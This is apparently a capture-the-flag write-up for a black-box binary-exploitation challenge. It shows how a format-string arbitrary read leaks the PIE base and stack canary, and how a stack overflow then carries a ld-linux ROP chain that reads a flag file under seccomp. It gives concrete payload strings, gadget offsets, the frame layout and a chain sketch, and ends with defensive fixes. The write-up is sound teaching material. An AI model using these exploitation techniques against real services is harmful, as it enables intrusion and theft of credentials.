# ATLAS Tasking — format-string arbitrary read → stack ROP under seccomp, black-box

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Binary Exploitation (BX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.3.164.151:9000` — `ATLASD v1.0` |
| **Flag** | `FLAG{c0ffee1234deadbeef5678cafef00dba}` |

**Print edition:** [`pdf/atlas-tasking.pdf`](../pdf/atlas-tasking.pdf)


## TL;DR

ATLAS is a tiny (~4 KB of `.text`) x86-64 PIE daemon speaking a compact binary protocol on TCP/9000,
with the service binary *not* provided — only the stock `ld-linux-x86-64.so.2` for offline gadget
analysis. Two bugs carry it: `cmd 0x01` passes attacker text to `__snprintf_chk` *as the format string*
(`%n` blocked by FORTIFY), and `cmd 0x02` copies up to 65,535 bytes into a 256-byte stack buffer. The
format string yields arbitrary read (PIE base via `link_map`, canary via slot 67); the overflow lands
an `ld-linux`-only ROP chain (`openat`+`read`+`write`) that reads `/flag.txt` under a seccomp filter
that kills `execve`.

## The brief

> ATLAS — the Automated Tasking and Link Acquisition System — is a hardened ground-station daemon that
> pushes mission-critical tasking instructions to remote orbital assets, and it is now one of the
> Signal Grid nodes The Broadcaster controls. It communicates over a compact binary protocol on TCP and
> enforces strict access controls; an operator credential is held in a file readable only by the
> daemon's own execution context. Retake it and lift the credential. The atlasd service binary is not
> provided (black-box); the target's stock dynamic loader (ld-linux-x86-64.so.2) is attached for
> offline gadget analysis.

**Flag format:** `FLAG{0p3r4t0r_cr3d3nt14l}` · **Skills:** black-box reversing, format string, link_map traversal, ROP under seccomp

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.3.164.151:9000` (TCP) — banner `ATLASD v1.0` |
| Service | `atlasd` — not supplied; recovered at runtime from memory |
| Supplied artefacts | `ld-linux-x86-64.so.2` (glibc 2.36 dynamic loader) — the gadget source |
| Credentials | none — the credential is a file read as uid 999 (`atlas`) |

The loader-only handout was the design brief: recover the binary *from memory*, and use `ld-linux`
gadgets for control flow. Nothing else was supplied — no binary, no libc offset table beyond the loader
itself — so every address had to be derived from a leak we built first, then checked against the
handout before it was trusted.

## Attack chain at a glance

```text
 [1] cmd 1 → __snprintf_chk(out,512,1,512,fmt)     format string, %n blocked by FORTIFY
      │  arguments mirror the PREVIOUS frame's output buffer → data planted in frame N is
      │  dereferenced in frame N+1  →  arbitrary read
      ▼
 [2] _r_debug → link_map → .dynamic / .strtab / PLT   → PIE base + imports (binary never provided)
      ▼
 [3] Canary at format slot 67     consume 1–66 with %hhx to stay under the 512-byte output cap
      ▼
 [4] cmd 2 → memcpy(stackbuf[256], malloc_payload, len)   overflow up to 65535 bytes
      │  handler re-execs /proc/self/exe --handle and installs seccomp (kills execve/fork/clone)
      ▼
 [5] ld-linux 2.36 ROP           openat → read → write, scratch on the stack
      └─▶ /flag.txt as uid 999 atlas
          FLAG{c0ffee1234deadbeef5678cafef00dba}
```

## Reconnaissance

1. Fingerprint the surface.

```bash
$ nmap -sV -Pn -p 9000 10.3.164.151
9000/tcp open  cslistener
|_banner: ATLASD v1.0
```

2. Recover the framing by differential probing: `frame = [cmd:1][len:2 BE][payload:len]`, one command
per connection. `cmd 0x01` echoes its payload (≤ 511 bytes; 512+ closes the connection); `cmd 0x02`
replies `TASK QUEUED\n` and closes.

3. Prove the printf bug with format specifiers:

```text
payload "%p.%p.%p.%p"  ->  0x7f....d0.0x6331343066377830.0x302e306436363961...
```

**Read:** a printf-class bug in `cmd 1`; crash boundaries show `cmd 1` accepts 1–511 and dies at 512,
while `cmd 2` reads a full `malloc` chunk and `memcpy`s it onto a 256-byte stack buffer.

## The investigation

### Hypothesis 1 — `%n` write primitive

Every write attempt killed the process with no output. The recovered disassembly showed
`__snprintf_chk(out, 512, 1, 512, fmt)`: FORTIFY mode with a writable format string aborts on `%n`.
That ruled out the whole "format string write" family and forced the second bug (`memcpy`) to become
the control-flow vector.

### Hypothesis 2 — the format arguments are the register save area

They are not. Empirically, argument *N* reads the **previous frame's echoed output buffer** at offset
`8*(N-2)` — data planted in frame *N* is referenceable in frame *N+1*. Two constraints: the internal
copy stops at the first `0x00` (so addresses with a zero in the low six bytes need a 15-byte "clear"
frame first), and glibc positional parsing wants arguments contiguous from 1.

### Hypothesis 3 — recover the whole binary from the leak

`%1$p` always leaks `ld_base + 0x46d0`. Walking `_r_debug` (`ld_base + 0x34118`) → `r_map` →
`link_map.l_addr` gives the PIE base, and `.dynamic` then yields `DT_STRTAB`, `DT_SYMTAB`, `DT_JMPREL`
and the GOT — a white-box view of a black-box binary, including the seccomp filter and the
re-exec-per-connection design.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| `%n` format-string write | silent process kill | `__snprintf_chk` FORTIFY aborts `%n` on writable fmt |
| `execve("/bin/sh")` shell chain | killed by seccomp | `execve`/`clone` family → `SECCOMP_RET_KILL_PROCESS` |
| `.bss` scratch buffers (`base+0x4400`) | reads as zero, writes return `EFAULT` | the exec'd handler maps but won't write that page |
| 67 `%p` conversions for the canary | exceeds the 511-byte output cap | use `%hhx` to consume slots cheaply |

The pattern: three independent "obvious" techniques were each blocked by a different mitigation
(FORTIFY, seccomp, exec semantics). Each had to be read precisely and worked around, not fought. The
common lesson: when a standard technique dies silently, read the *call site* — the `_chk` variant, the
filter's default action, the exec boundary — before changing strategy.

## The breakthrough

The decisive observation was that the format arguments mirror the *previous frame's output buffer*, not
the register save area. Once we planted data one frame ahead and consumed it in the next, reads became
deterministic — and finding that the payload copy stops at `0x00` explained a whole class of "off by
one byte" crashes. The 15-byte clear frame is what turned flaky leaks into a reliable arbitrary read,
which then walked `link_map → .dynamic` and revealed the seccomp filter and the re-exec design before
we had written a single overflow.

## Exploitation

### 1. Arbitrary read

```text
frame 1  payload: "P"*8 + p64(addr) + "Q"*48      # literal -> copied into out[]
frame 2  fmt:     "%1$p%2$p%3$s"                  # %3$s dereferences addr
```

### 2. PIE and loader base

```text
%1$p            -> ld_base + 0x46d0
_r_debug        = ld_base + 0x34118
r_map           = qword at _r_debug+8
link_map[0].l_addr = PIE base   ->  .dynamic -> DT_STRTAB/DT_SYMTAB/DT_JMPREL
```

The GOT map (`__snprintf_chk@0x3f28`, `free@0x3f30`, `write@0x3f48`, `strlen@0x3f50`, …) and the
import list (`execv`, `fork`, `dup2`, `socket`, `bind`, `listen`, `accept`, `prctl`) confirmed the
parent/handler split and the seccomp policy.

### 3. Stack canary

`task()` stores `fs:0x28` at `buf+0x108`; the echo function stores the same canary at `out+0x208`, which
is format argument **67**. A bare `%67$p` fails (glibc wants contiguous positional args), and 67 `%p`
would overflow the 511-byte cap, so the low slots are consumed two hex digits at a time:

```text
"%1$hhx%2$hhx...%66$hhx%67$p"   ->  ...0x<canary>   (low byte 00)
```

### 4. ROP under seccomp

`execve` is forbidden, so the chain is pure syscalls from the supplied `ld-linux` 2.36:

| gadget / syscall | loader offset |
|---|---|
| `pop rdi ; ret` | `0x324f` |
| `pop rsi ; ret` | `0x3ac1` |
| `pop rax ; pop rdx ; pop rbx ; ret` | `0x1abee` |
| `xor eax,eax ; syscall ; … ; ret` (read) | `0x20b70` |
| `mov edx,esi ; mov eax,0x101 ; … syscall ; ret` (openat) | `0x20b0c` |
| `mov eax,1 ; syscall ; … ; ret` (write) | `0x20bc0` |
| `mov eax,0xd9 ; syscall ; … ; ret` (getdents64) | `0x206fc` |

Scratch buffers must be **on the stack** (`leaked_stack - 0x400`), not `.bss`. The first chain reads a
second-stage path string from the socket itself, so one chain reads any file:

```python
read(3, S, 0x100)          # second stage: "/path\0" appended after the frame
openat(AT_FDCWD, S, 0)     # fd 4 (0/1/2/3 are the socket)
read(4, O, 0x400)
write(3, O, 0x400)
```

Payload layout against `task()`'s frame: `buf[256]`, 0x100 padding, canary at `0x108`, saved
`rbx/rbp/r12` at `0x110/0x118/0x120`, return address at `0x128`.

### 5. Finding the credential

`/proc/self/status` confirmed uid 999 (`atlas`); a `getdents64` chain
(`openat(path, O_DIRECTORY|O_RDONLY)` → `getdents64(4, O, count)` → `write`) listed `/` — the entries
`home lib64 root dev bin lib usr sys tmp boot mnt opt media proc etc var sbin srv run` plus `.dockerenv`
and `flag.txt` (a regular file, readable only as uid 999). Reading it through the chain twice,
independently, returned the flag.

## Capturing the flag

```text
FLAG{c0ffee1234deadbeef5678cafef00dba}
```

Validated by format (`FLAG{0p3r4t0r_cr3d3nt14l}`-style, 16-byte hex) and by two independent runs
returning the identical string through separate connections — no transcription, no offline guess.

## How we solved it — reasoning

- **Frame discovery by differential probing.** Single-shot connections with varying bytes exposed the
  3-byte header, one command per connection, and two live commands; `%p` conversions immediately
  proved a printf bug.
- **Why `%n` never worked.** FORTIFY mode with a writable format string aborts on `%n` — when a `%n`
  dies silently, check for a `_chk` variant before assuming a bad target address.
- **Understanding the argument layout instead of guessing.** The slots mirror the previous frame's
  output buffer; planting one frame ahead and consuming in the next made reads deterministic.
- **Turning the leak into white-box analysis.** `_r_debug → link_map → .dynamic` yielded the PIE base,
  the import list, and the handler logic — including the seccomp filter and re-exec design, both of
  which changed the exploit (avoid `execve`, complete within one connection).
- **Canary recovery without `%n`.** `%hhx` (max two hex digits per argument) consumed slots 1–66 under
  the cap and left `%67$p` visible.
- **Why the first ROP chains failed.** Two red herrings: `execve` is killed by seccomp, and `.bss`
  scratch read as zero but returned `EFAULT` on write. Stack scratch + `openat/read/write` worked on
  the first try.
- **Operational resilience.** The lab instance moved mid-run (`10.3.101.102` → `10.3.164.151`); the
  tunnel handshake was healthy but every port was filtered, which is the signature of a stale instance
  rather than a dead tunnel. Re-probing the new access IP after a reset and re-running the same scripts —
  nothing is keyed to the old instance beyond ASLR — resumed the work unchanged.

## Traps and gotchas

- **`__snprintf_chk(..., flag=1, ...)` blocks `%n`** on a writable format string — test a benign `%n`
  before building a write plan.
- **Format arguments come from the previous frame's output buffer**, not the register save area —
  verify the mapping empirically with distinct 8-byte markers.
- **A `0x00` byte in the low six bytes of a planted address truncates the copy** — clear the slot
  first, then re-plant.
- **Per-connection `exec` gives fresh ASLR** but state persists across frames in one connection — do
  leak → overflow in the *same* connection.
- **`.bss` can be mapped-but-unwritable across an `exec`** — stack scratch is the safer default.
- **Output is capped by `snprintf(out, 512, …)`** — use `%hhx` padding to reach high positional args.
- **Expect TCP buffering flakiness on the second-stage read** — retry the chain before blaming offsets.
- **`ld_base` from `%1$p` must be fingerprinted, not assumed.** The leak is a fixed loader function
  (`ld_base + 0x46d0`); a later `%s` at that address matching the handout byte-for-byte (and
  `ld_base+1` printing `\x7fELF`) is what pins it unambiguously before any gadget offset is used.

## Defending against this

- **Pass a literal format string** — `snprintf(out, 512, "%s", buf)` — so the input can never reach the
  format position, removing the arbitrary read that revealed the entire binary.
- **Bound `cmd 0x02` to the destination size**, and use a length-prefixed copy that refuses
  `len > sizeof(stackbuf)` instead of a 16-bit clamp.
- **Keep the daemon's `--handle` mode from being re-reachable** — the per-connection re-exec of
  `/proc/self/exe` is what made the binary self-disclosing through `link_map`; it is also avoidable.
- **Harden the seccomp filter's default action to deny** (not allow) and drop `getdents64`/`openat`
  unless the daemon genuinely needs them — directory listing is what located `flag.txt`.
- **Run the credential behind a short-lived capability handoff**, not as a uid-999-readable file that
  the daemon's own syscalls can reach.

## Appendix — gadget table

| target | offset |
|---|---|
| `ld_base + 0x46d0` | leaked by `%1$p` |
| `_r_debug` | `ld_base + 0x34118` |
| `__free_hook`-style GOT map | `base+0x3f28..0x3f50` |
| canary | format slot 67 |
| return addr leak | format slot 65 (`base + 0x684`) |

## Tags

`pwn`, `format-string`, `arbitrary-read`, `link_map`, `stack-canary`, `rop`, `seccomp`, `openat`, `getdents64`, `black-box`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.3.164.151`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
